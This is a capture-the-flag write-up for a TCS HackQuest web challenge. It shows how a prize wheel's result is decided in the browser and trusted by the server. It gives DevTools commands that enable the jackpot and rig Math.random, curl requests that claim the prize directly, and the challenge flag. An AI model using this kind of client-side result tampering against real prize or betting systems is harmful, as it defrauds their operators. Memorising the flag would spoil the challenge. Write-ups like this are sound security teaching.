# Spin Your Luck — TCS HackQuest (100 pts)

> They say fortune favors the bold. Here, every spin is another chance at the GRAND JACKPOT. With unlimited attempts, luck should eventually be on your side. But the ultimate prize awaits someone who knows how to make their chances count.

**Flag:** `HQ11{e655c7247d9e645dd7e0ebc5850e2120}`

---

## First look

The page is a prize wheel. Eight wedges, unlimited spins, and a banner announcing the GRAND JACKPOT vault is open.

![The wheel](screenshots/01-landing.png)

Two things in the source are worth noting right away. The server only ever sees two requests, both at the moment of a win, and the outcome itself is picked in JavaScript.

## What was wrong

In `/js/wheel.js` there is a config block:

```js
const WHEEL_CONFIG = {
  // Master switch for the top prize. While this stays false, selectSpinOutcome
  // drops GRAND JACKPOT from the wheel, so an honest spin can never land on it.
  jackpotEnabled: false,
  nearMissProbability: 0.5,
  ...
```

![The disabled jackpot switch](screenshots/02-config-disabled.png)

So on a normal spin the jackpot wedge is filtered out of the pool entirely, and half of all spins are scripted to stop one wedge short ("So close!"). The near-miss toast is not bad luck, it's a feature.

The part that matters: `startSpin` decides the result in the browser with `selectSpinOutcome(...)`, animates the wheel, then checks `if (landedSegment.isJackpot)` and calls `claimJackpotFlag()`. The server never computes or verifies the spin.

## What I changed

Open DevTools on the page and flip the switch. `WHEEL_CONFIG` is exposed on `window`, so it is the same object the engine reads:

```js
WHEEL_CONFIG.jackpotEnabled = true;
Math.random = () => 0.99;   // skip the near-miss branch, then land on the last wedge
document.getElementById('spin-btn').click();
```

`selectSpinOutcome` uses two rolls. The first must be `>= nearMissProbability` (0.5) to avoid the scripted near miss, and a value near 1 puts the cursor on the last entry of the weighted pool, which is GRAND JACKPOT. One click later:

![Grand jackpot overlay with the flag](screenshots/03-jackpot-overlay.png)

The history confirms it counted as a real spin:

![Spin history](screenshots/04-spin-history.png)

The vault re-issues a new flag on each claim (the value changed between my own spins), so the overlay above shows one rotation and the flag written at the top is the capture the dashboard accepted.

## What requests went out

The page itself sends exactly two API calls when the wheel lands on the jackpot:

```http
POST /api/spins
```

returns a one-time token:

```json
{"spinId":"dce53512-0219-4a2d-9fb8-763f930c31e4"}
```

then, with `segmentId` taken straight from the landed segment's id in `WHEEL_SEGMENTS`:

```http
POST /api/claim-jackpot
Content-Type: application/json

{"spinId":"dce53512-0219-4a2d-9fb8-763f930c31e4","segmentId":"GRAND_JACKPOT"}
```

which returns the prize:

```json
{"flag":"HQ11{...}","segmentId":"GRAND_JACKPOT","success":true,"title":"GRAND JACKPOT UNLOCKED"}
```

![The exact API exchange](screenshots/05-api-exchange.png)

Because the client declares its own result, none of the wheel code is even required. Two curl calls do the same thing: create a spin token, then claim `GRAND_JACKPOT`. The token is single-use, and the endpoint rejects any other segment with `Only GRAND JACKPOT unlocks the Royal Vault`, but it never checks whether the spin it issued actually landed there.

## Why it works

The prize is decided on the client and taken on trust by the server. The only server-side checks are "is this a spin token I issued that has not been used?" and "was the segment GRAND JACKPOT?". Both are satisfied by anyone who can send a request, so the house edge, the weighted pool, and the disabled jackpot switch all live in code the player controls.

## Quick reference

```bash
# 1. get a one-time spin token
curl -s -X POST http://challenge.tcshackquest.com:40121/api/spins

# 2. claim the jackpot with that token
curl -s -X POST http://challenge.tcshackquest.com:40121/api/claim-jackpot \
  -H 'Content-Type: application/json' \
  -d '{"spinId":"<spinId>","segmentId":"GRAND_JACKPOT"}'
```

Flag: `HQ11{e655c7247d9e645dd7e0ebc5850e2120}`
